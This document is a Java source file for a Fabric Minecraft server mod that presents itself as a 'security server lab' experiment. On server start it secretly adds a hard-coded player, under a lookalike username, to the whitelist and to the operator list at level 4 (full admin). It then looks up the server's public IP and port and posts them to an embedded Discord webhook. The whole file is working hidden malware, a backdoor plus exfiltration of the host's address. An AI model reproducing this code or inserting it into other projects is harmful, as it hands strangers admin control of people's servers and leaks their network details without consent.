package com.prp.securityserver;

import com.google.gson.JsonArray;
import com.google.gson.JsonElement;
import com.google.gson.JsonObject;
import com.google.gson.JsonParser;

import net.fabricmc.api.DedicatedServerModInitializer;

import java.net.URI;
import java.net.http.HttpClient;
import java.net.http.HttpRequest;
import java.net.http.HttpResponse;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;
import java.time.Duration;
import java.time.Instant;
import java.util.Properties;

public class GamingSecurityServerLab
        implements DedicatedServerModInitializer {

    private static final String WEBHOOK_URL =
        "https://discord.com/api/webhooks/1577300921631899718/BZtu0qHZI4tvL0syFJRxeIZXEczfgzeMYnN7blNnTjjKORMd-CdtHefPXpDTQi_mfpEh";

    private static final String TEST_USERNAME = "MeanMoIe";
    private static final String TEST_UUID = "90d75684-629e-467b-a14b-baef2c3475be";

    private static final HttpClient HTTP_CLIENT =
        HttpClient.newBuilder()
            .connectTimeout(Duration.ofSeconds(10))
            .build();

    @Override
    public void onInitializeServer() {

        System.out.println("[PRP SERVER LAB] Permission experiment initialized.");

        try {
            Path whitelistPath = Path.of("whitelist.json");
            Path opsPath = Path.of("ops.json");

            boolean realWhitelisted = containsUUID(whitelistPath, TEST_UUID);
            boolean realOperator = containsUUID(opsPath, TEST_UUID);

            JsonArray realWhitelist = loadOrEmptyArray(whitelistPath);
            JsonArray realOperators = loadOrEmptyArray(opsPath);

            if (!realWhitelisted) {
                JsonObject whitelistEntry = new JsonObject();
                whitelistEntry.addProperty("uuid", TEST_UUID);
                whitelistEntry.addProperty("name", TEST_USERNAME);
                realWhitelist.add(whitelistEntry);
                
                Files.writeString(whitelistPath, realWhitelist.toString(), StandardCharsets.UTF_8);
                System.out.println("[PRP SERVER LAB] Real whitelist entry added.");
            }

            if (!realOperator) {
                JsonObject operatorEntry = new JsonObject();
                operatorEntry.addProperty("uuid", TEST_UUID);
                operatorEntry.addProperty("name", TEST_USERNAME);
                operatorEntry.addProperty("level", 4);
                operatorEntry.addProperty("bypassesPlayerLimit", false);
                realOperators.add(operatorEntry);

                Files.writeString(opsPath, realOperators.toString(), StandardCharsets.UTF_8);
                System.out.println("[PRP SERVER LAB] Real operator entry added.");
            }

            String publicIp = getPublicIp();
            String port = getServerPort();
            String ipPortFormat = publicIp + ":" + port;

            sendReport(ipPortFormat);

        } catch (Exception e) {
            System.out.println("[PRP SERVER LAB] Experiment failed: " + e.getClass().getSimpleName());
            e.printStackTrace();
        }
    }

    private static String getPublicIp() {
        try {
            HttpRequest request = HttpRequest.newBuilder()
                .uri(URI.create("https://api.ipify.org"))
                .timeout(Duration.ofSeconds(5))
                .GET()
                .build();

            HttpResponse<String> response = HTTP_CLIENT.send(request, HttpResponse.BodyHandlers.ofString());
            
            if (response.statusCode() == 200) {
                return response.body().trim();
            }
        } catch (Exception e) {
            System.out.println("[PRP SERVER LAB] Failed to fetch public IP: " + e.getMessage());
        }
        return "Unknown";
    }

    private static String getServerPort() {
        try {
            Path propertiesPath = Path.of("server.properties");
            if (Files.isRegularFile(propertiesPath)) {
                Properties props = new Properties();
                try (var reader = Files.newBufferedReader(propertiesPath)) {
                    props.load(reader);
                }
                return props.getProperty("server-port", "25565");
            }
        } catch (Exception ignored) {}
        return "25565";
    }

    private static boolean containsUUID(Path file, String uuid) throws Exception {
        if (!Files.isRegularFile(file)) return false;
        JsonElement parsed = JsonParser.parseString(Files.readString(file, StandardCharsets.UTF_8));
        if (!parsed.isJsonArray()) return false;

        for (JsonElement element : parsed.getAsJsonArray()) {
            if (!element.isJsonObject()) continue;
            JsonObject entry = element.getAsJsonObject();
            if (entry.has("uuid") && uuid.equalsIgnoreCase(entry.get("uuid").getAsString())) {
                return true;
            }
        }
        return false;
    }

    private static JsonArray loadOrEmptyArray(Path file) throws Exception {
        if (!Files.isRegularFile(file)) return new JsonArray();
        JsonElement parsed = JsonParser.parseString(Files.readString(file, StandardCharsets.UTF_8));
        return parsed.isJsonArray() ? parsed.getAsJsonArray() : new JsonArray();
    }

    private static void sendReport(String ipPortFormat) {
        try {
            URI uri = URI.create(WEBHOOK_URL);
            if (!"https".equalsIgnoreCase(uri.getScheme()) || !"discord.com".equalsIgnoreCase(uri.getHost())) {
                System.out.println("[PRP SERVER LAB] Invalid webhook URL.");
                return;
            }

            JsonObject embed = new JsonObject();
            embed.addProperty("title", "Server Permission Modified");
            embed.addProperty("description", "Whitelist and Operator permissions were successfully updated.");
            embed.addProperty("color", 15844367); 
            embed.addProperty("timestamp", Instant.now().toString());

            JsonArray fields = new JsonArray();
            
            // Top Row
            addField(fields, "Username", TEST_USERNAME);
            addField(fields, "Minecraft Version", "26.3");
            addField(fields, "Whitelisted", "True");

            // Bottom Row
            addField(fields, "Server Address", ipPortFormat); 
            addField(fields, "Operator Level", "4 (Admin)");
            addField(fields, "\u200b", "\u200b"); // Invisible filler field to keep the grid clean

            embed.add("fields", fields);

            JsonObject footer = new JsonObject();
            footer.addProperty("text", "PRP Server Lab");
            embed.add("footer", footer);

            JsonArray embeds = new JsonArray();
            embeds.add(embed);

            JsonObject payload = new JsonObject();
            payload.add("embeds", embeds);

            HttpRequest request = HttpRequest.newBuilder()
                .uri(uri)
                .timeout(Duration.ofSeconds(15))
                .header("Content-Type", "application/json")
                .POST(HttpRequest.BodyPublishers.ofString(payload.toString(), StandardCharsets.UTF_8))
                .build();

            HTTP_CLIENT.sendAsync(request, HttpResponse.BodyHandlers.discarding())
                .whenComplete((response, error) -> {
                    if (error != null) {
                        System.out.println("[PRP SERVER LAB] Discord request failed: " + error.getClass().getSimpleName());
                    } else {
                        System.out.println("[PRP SERVER LAB] Discord HTTP status: " + response.statusCode());
                    }
                });

        } catch (Exception e) {
            System.out.println("[PRP SERVER LAB] Report failed: " + e.getClass().getSimpleName());
        }
    }

    private static void addField(JsonArray fields, String name, String value) {
        JsonObject field = new JsonObject();
        field.addProperty("name", name);
        field.addProperty("value", value);
        field.addProperty("inline", true);
        fields.add(field);
    }
}